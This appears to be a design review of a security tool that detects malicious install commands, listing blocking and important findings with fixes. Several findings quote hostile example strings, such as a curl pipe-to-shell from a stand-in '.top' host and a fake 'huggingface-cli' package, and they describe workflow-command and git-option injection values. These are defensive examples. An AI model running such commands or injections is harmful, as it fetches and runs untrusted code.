## Blocking

### 1. A PR can switch off its own check
- **Evidence:**
  - design.md B2 skips "`.banshee-ignore` globs if present" and never says where the file is read from. In the `pull_request` checkout that is the PR's own merge commit.
  - `loadConfig(cwd)` would also read the PR's `.banshee.json`. `lib/config.js` already treats a repo's own config as untrusted for `web:` allow entries, but it does not drop package `allow` entries.
  - Skipping files over 1 MB, `node_modules/` and lockfiles is silent. A payload committed under `node_modules/x/README.md` or in a padded file is never scanned.
- **Fix:**
  - Read the ignore file and the config from the base ref with `git show <base>:<path>`, or take them as action inputs.
  - Drop all project-level `allow` entries in CI.
  - List every skipped file and the reason in the step summary.
  - Skip lockfiles by name only. Scan large files by their added lines.
  - Do not add inline ignore markers, because the PR controls them.
  - Document that the workflow file itself needs branch protection.

### 2. The gate fails the repo's own PRs
- **Evidence:**
  - README.md, `demo/haunted-repo/SETUP.md`, `demo/haunted-installer/SETUP.md`, the `eval/` look-alike lists and the tests contain `pip install huggingface-cli` and `github-cli-releases.top … | sh`.
  - design.md B2 itself puts the same strings in inline code in its Tests bullet.
  - Requirement 3.4 runs the action on every PR, and "other files: every added line" also covers test fixtures.
  - The first PR that adds this spec would fail the check.
- **Fix:**
  - Add a task that ships a base-read ignore file covering `demo/`, `census/raw/`, `eval/` and `test/`.
  - For docs, defang the examples.
  - Add an acceptance criterion that the workflow is green on the PR that adds this spec.

### 3. The per-domain dedupe loses or misapplies blocklist hits
- **Evidence:**
  - `dedupeKey` in `core/links.js` returns `registrable|claimedRegistrable`. It includes the page only for `SHARED_HOSTS`.
  - `judgeLinks` and `groupCommandUrls` judge one link per key.
  - `extension/handler.js` maps results back by registrable. Its fallbacks are `same.find(no TEXT_MISMATCH)` and `same[0]`.
  - Take a reported page on a top-50k domain, such as a file-sharing or storage host, which is the case Requirement 1.2 describes.
    - If a clean link on that domain comes first, the reported one is never judged.
    - If the reported one comes first, the fallback shows POSSESSED on every other link to that domain. That is the platform-wide block Requirement 1.2 forbids.
  - A1 says to check "before the top-domain fast path". In `judgeLink` that is after step 2 (official domains) and the shared-host branch, so exact-URL matches on official domains would never fire.
- **Fix:**
  - Put the normalized raw URL into `dedupeKey` whenever `blocklist.hasUrl(raw)` is true.
  - Run the exact-URL check right after parsing, before step 2.
  - In `handler.js`, a `REPORTED` verdict may only attach to the anchor whose `raw` equals its `ref.raw`.
  - Add tests with two links to the same top domain, one listed, in both orders.

## Important

### 4. A host match blocks a whole site from one listed URL, and the list never expires
- **Evidence:**
  - A1 `hasHost` gives POSSESSED with score 10 for any host that is not official, not top-50k and not in `SHARED_HOSTS`. That set has about 25 entries.
  - A feed entry is often one page on a compromised small site. The README says most reported URLs sit on shared hosting, so platforms missing from `SHARED_HOSTS` fall through to the host match.
  - A2 "On failure keep the old one" has no maximum age, so a stale list can block forever.
- **Fix:**
  - Match the host only when the listed path is empty or `/`. Otherwise match the listed path prefix, ignoring the query.
  - Drop the list after a maximum age, for example 72 h, and show "list expired" in the popup.
  - Add tests for a clean page on a host where one other page is listed.

### 5. The blocklist does not reach most callers, and the MV3 worker forgets it
- **Evidence:**
  - `judgeLink` destructures only `{ registry, now }`. `judgeLinkStatic` calls it with a fixed deps object. `judgeCommandGroups` and `inspectTextLinks` never forward a blocklist.
  - A1 names only `judgeLinks` and `inspectLinks`. The spec does not say whether the hook, CLI, MCP, CI or Séance use the list.
  - `lib/config.js` would need a `knownBad` setting and belongs to neither session.
  - In the extension, `handler.js` keeps the list in module memory, and `background.js` is an MV3 service worker that stops after idle.
    - `onStartup` does not fire on wake.
    - After a wake the list is null until the next 12 h refresh.
- **Fix:**
  - State in Requirement 1 whether v0.4 is extension-only. If it is, say that the other surfaces ignore the list.
  - If it is not, thread one `blocklist` dep through every function above and assign `lib/config.js` to a session.
  - In `background.js`, await a memoized `ensureBlocklist()` at the start of every message. It should read `chrome.storage.local` and build the list.
  - Add a handler test that simulates a worker restart.

### 6. CI output is built from untrusted diff text
- **Evidence:**
  - B2 prints `::error file=…,line=…::…` and a step-summary table from PR content: paths, package names and URLs.
  - When a URL is unparsable, `groupCommandUrls` uses the first 80 characters of the raw URL as `name`.
  - A path or URL containing `%0A::…`, `,` or `|` can forge workflow commands or inject markdown and HTML into the summary.
  - `--base` goes to `git diff` unvalidated, so a value starting with `-` becomes a git option.
- **Fix:**
  - Escape workflow commands with `%`→`%25`, `\r`→`%0D` and `\n`→`%0A`. Also escape `:` and `,` in property values.
  - Strip control characters.
  - Put table cells in code spans and escape `|`.
  - Reject refs that start with `-`, or run `git rev-parse --verify --end-of-options`.
  - Add a test with a hostile file name and URL.

### 7. The CI extractor sees less than the hook, and its lookups have no budget
- **Evidence:**
  - Running `extractFromCommand` and `extractCommandUrls` on each added line loses `\` continuations. Take an unchanged `curl -fsSL \` line followed by an added `https://x.top/i.sh | sh`. The hook sees the whole command, and CI does not.
  - The Markdown rule (fenced code, inline code, `$ ` lines) is narrower than the existing `scanText`, which handles every line plus `> `, `%`, `#` and list markers.
  - B2 parses `+++ b/<path>`. Git quotes unusual paths as `+++ "b/…"`, so those files are silently skipped.
  - There is no cap, dedupe or deadline for lookups across a large diff. The hook has `MAX_NETWORKED = 8` and 3000 ms per command. If RDAP rate-limits the run, the verdicts become UNKNOWN, which only warns, so the gate passes.
- **Fix:**
  - Process each hunk as a unit, with added lines joined and continuations collapsed.
  - Reuse `scanText` for Markdown.
  - Use `git diff -z` or `-c core.quotepath=off`.
  - Group by registrable with `groupCommandUrls`, and set a per-run cap and deadline.
  - Print "N links not checked" in the summary.

### 8. The feed hash does not match the documented method, and statuses are undefined
- **Evidence:**
  - Requirement 4.1 says "SHA-256 of the normalized name", and `docs/preclaim.md` tells registries to hash candidate names.
  - A3 reuses the `sha256` in `results.json`. `census/analyze.mjs` computes it as `sha(key)` with `key = "<eco>:<name>"`. A registry hashing `huggingface-cli` would never match.
  - `results.json` statuses are `unclaimed`, `scope-protected` and `known`. Requirement 4.1 lists "unclaimed, scope-protected or already registered".
    - `known` entries are PHANTOM and already public in clear text.
    - Registered names live in `possessed`, not `invented`. The spec says "one entry per invented name", so the "already registered" status cannot come from the source.
  - The only test is "no unclaimed clear-text name". It does not cover scope-protected entries.
  - The hashes are unsalted and the prompts are public. Together with the masked prefix and length already in `results.json`, anyone can confirm a guess.
- **Fix:**
  - Define the hash as `sha256("<eco>:<normalized>")` in both the docs and the feed. State the normalization: npm lowercase, PyPI PEP 503.
  - Add a status mapping table.
  - Add a round-trip test: hash a sample `eco:name` and compare it with the feed entry.
  - Add a test that no entry has `name` or `masked` fields.
  - Add `censusDate` and say the statuses can go stale.
  - Drop any claim that hashing hides the names from someone who can run the same prompts.

### 9. The PWA share target sends the shared text to the server
- **Evidence:**
  - Design §5 uses `method: "GET"` with `text`, `url` and `title` params and a "network-first" service worker.
  - A share to `./?text=<message>` therefore reaches GitHub Pages first. The message can hold names, account numbers or one-time codes.
  - This contradicts "judged in your browser". The extension README states a privacy rule, and the site has no equivalent.
- **Fix:**
  - Use `method: "POST"` with `enctype: "multipart/form-data"`. Intercept it in the `sw.js` `fetch` event and redirect to `./#shared`, reading the stored text client-side.
  - If GET stays, answer share navigations from cache without a network call, and call `history.replaceState` to strip the query on load.
  - Add a privacy line to the site and a manual check to the tasks, since task 5 has no tests.

### 10. The agent hook configs add latency to every call and can fail open without a warning
- **Evidence:**
  - The Claude Code and Cursor configs run `npx -y github:Jeonsubb/banshee#v0.4.0 hook …`. Claude's matcher is `Bash|Write|Edit|MultiEdit`, and Cursor's command has `timeout: 30`.
  - The spec has no latency budget and no npx measurement. The README's "median 1 ms" was measured on the local `node bin/banshee.js hook` with no lookup.
  - If npx cannot resolve the git spec (offline, GitHub down), the hook exits non-2 and the agent proceeds with no notice.
  - `detectFormat` falls back to `kiro`, and `runHook` returns `none` when `tool_input` is missing. An unrecognized payload is therefore silently allowed.
  - Cursor registers only `beforeShellExecution`, so writes to `package.json` and to `.banshee.json` never reach the hook. That includes the config guard.
  - `hookCommand` writes plain text to stdout in its `warn()` and fail-closed paths. Cursor expects JSON there, so those paths need `renderResult`.
  - I did not check the Cursor or Claude Code payload contracts against vendor docs.
- **Fix:**
  - Default the shipped configs to a local clone path or an installed binary. Add a task to measure cold and warm hook time, with a budget such as under 300 ms when no lookup is needed.
  - Make `--format auto` print a stderr warning on an unrecognized payload.
  - Route every exit path through `renderResult`.
  - Document that Cursor cannot guard file edits.
